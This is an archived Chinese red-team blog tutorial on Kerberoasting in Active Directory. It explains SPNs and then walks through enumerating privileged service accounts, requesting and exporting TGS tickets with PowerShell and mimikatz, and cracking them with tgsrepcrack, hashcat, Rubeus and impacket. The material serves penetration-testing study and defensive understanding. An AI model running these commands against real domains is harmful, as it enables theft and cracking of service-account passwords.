---
title: Kerberos协议之Kerberoasting和SPN | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/kerberos-kerberoasting-spn
published_at: '2020-11-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
- Kerberoasting
- SPN
summary: 在之前Kerberos的TGSREQ & TGSREP过程中提到，只要用户提供的票据正确，服务就会返回自身hash加密的tgs票据，那么如果我们有一个域用户，就可以申请服务的tgs票据，本地爆破服务hash得到服务密码，这个过程叫做Kerberoasting。
license: 版权归原作者所有
content_hash: sha256:66e4c20f650e0999114f6b97bb542ee9c7b6c59899b92df8a22748b30aa6c80a
---

> **原文标题**：Kerberos协议之Kerberoasting和SPN | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/kerberos-kerberoasting-spn>
> **发布日期**：2020-11-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Kerberos协议之Kerberoasting和SPN

在之前Kerberos的TGSREQ & TGSREP过程中提到，只要用户提供的票据正确，服务就会返回自身hash加密的tgs票据，那么如果我们有一个域用户，就可以申请服务的tgs票据，本地爆破服务hash得到服务密码，这个过程叫做Kerberoasting。

Y4er2020年11月13日3 分钟阅读

[#Kerberos](/tags/Kerberos/)[#Kerberoasting](/tags/Kerberoasting/)[#SPN](/tags/SPN/)

文章目录

[SPN简介](#spn简介)[SPN的格式](#spn的格式)[SPN查询](#spn查询)[Kerberoasting利用](#kerberoasting利用)[使用powerview](#使用powerview)[使用powershell模块Active Directory](#使用powershell模块active-directory)[使用kerberoast](#使用kerberoast)[请求TGS](#请求tgs)[导出TGS](#导出tgs)[破解TGS](#破解tgs)[Invoke-Kerberoast](#invoke-kerberoast)[Rubeus](#rubeus)[impacket](#impacket)[参考](#参考)

填坑

在之前Kerberos的TGS_REQ & TGS_REP过程中提到，只要用户提供的票据正确，服务就会返回自身hash加密的tgs票据，那么如果我们有一个域用户，就可以申请服务的tgs票据，本地爆破服务hash得到服务密码，这个过程叫做Kerberoasting。而在域中，服务通过spn来作为唯一标识，所以本文介绍的是Kerberoasting和spn。

## SPN简介

SPN是服务器上所运行服务的唯一标识，每个使用Kerberos的服务都需要一个SPN

SPN分为两种，一种注册在AD上机器帐户(Computers)下，另一种注册在域用户帐户(Users)下

当一个服务的权限为Local System或Network Service，则SPN注册在机器帐户(Computers)下

当一个服务的权限为一个域用户，则SPN注册在域用户帐户(Users)下

## SPN的格式

```
serviceclass/host:port/servicename
```

1. serviceclass可以理解为服务的名称，常见的有www, ldap, SMTP, DNS, HOST等
2. host有两种形式，FQDN和NetBIOS名，例如server01.test.com和server01
3. 如果服务运行在默认端口上，则端口号(port)可以省略

我这里通过 `setspn -A MSSQLSvc/DM.test.local:1433 sqladmin` 注册一个名为MSSQLSvc的SPN，将他分配给sqladmin这个域管账户

![image.png](./images/01.png)

## SPN查询

spn查询实际上是通过ldap协议查询的，那么当前用户必须是域用户或者是机器账户。

```powershell
setspn -q */*
setspn -T test.local -q */*
```

![image.png](./images/02.png)

CN=Users的是域账户注册的SPN，CN=Computers是机器账户。

域内的任意主机都可以查询SPN，任何一个域用户都可以申请TGS票据。而我们爆破的话应该选择域用户进行爆破，因为机器用户的口令无法远程链接。

那么Kerberoasting思路如下：

1. 查询SPN寻找在Users下并且是高权限域用户的服务
2. 请求并导出TGS
3. 爆破

## Kerberoasting利用

首先需要寻找有价值的SPN

### 使用powerview

<https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1>

```powershell
Get-NetUser -spn -AdminCount|Select name,whencreated,pwdlastset,last
```

![image.png](./images/03.png)

### 使用powershell模块Active Directory

Active Directory只在域控的powershell上有

```powershell
import-module ActiveDirectory
get-aduser -filter {AdminCount -eq 1 -and (servicePrincipalName -ne 0)} -prop * |select name,whencreated,pwdlastset,lastlogon
```

![image.png](./images/04.png)

可以用三好学生师傅导出来的 <https://github.com/3gstudent/test/blob/master/Microsoft.ActiveDirectory.Management.dll>

```powershell
import-module .\Microsoft.ActiveDirectory.Management.dll
```

### 使用kerberoast

powershell: <https://github.com/nidem/kerberoast/blob/master/GetUserSPNs.ps1>

vbs: <https://github.com/nidem/kerberoast/blob/master/GetUserSPNs.vbs>

参数如下：

```
cscript GetUserSPNs.vbs
```

![image.png](./images/05.png)

### 请求TGS

请求指定服务的tgs

```powershell
$SPNName = 'MSSQLSvc/DM.test.local'
Add-Type -AssemblyNAme System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $SPNName
```

![image.png](./images/06.png)

请求所有服务的tgs

```powershell
Add-Type -AssemblyName System.IdentityModel
setspn.exe -q */* | Select-String '^CN' -Context 0,1 | % { New-Object System. IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }
```

### 导出TGS

```
kerberos::list /export
```

### 破解TGS

<https://github.com/nidem/kerberoast/blob/master/tgsrepcrack.py>

```
./tgsrepcrack.py wordlist.txt test.kirbi
```

### Invoke-Kerberoast

不需要mimikatz，直接导出hash为hashcat能破解的。

<https://github.com/EmpireProject/Empire/blob/6ee7e036607a62b0192daed46d3711afc65c3921/data/module_source/credentials/Invoke-Kerberoast.ps1>

```powershell
Invoke-Kerberoast -AdminCount -OutputFormat Hashcat | fl
```

![image.png](./images/07.png)

hashcat

```
hashcat -m 13100 /tmp/hash.txt /tmp/password.list -o found.txt --force
```

### Rubeus

```
Rubeus.exe kerberoast
```

### impacket

1. <https://github.com/maaaaz/impacket-examples-windows/>
2. <https://github.com/SecureAuthCorp/impacket>

```
python .\GetUserSPNs.py -request -dc-ip 172.16.33.3 -debug test.local/jack
```

![image.png](./images/08.png)

hashcat直接跑

## 参考

1. <https://3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-Kerberoasting/>
2. <https://uknowsec.cn/posts/notes/%E5%9F%9F%E6%B8%97%E9%80%8F-SPN.html>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos协议之非约束委派**](/posts/kerberos-unconstrained-delegation/)

[下一篇 →**Kerberos协议之黄金票据和白银票据**](/posts/kerberos-golden-ticket-and-silver-ticket/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)
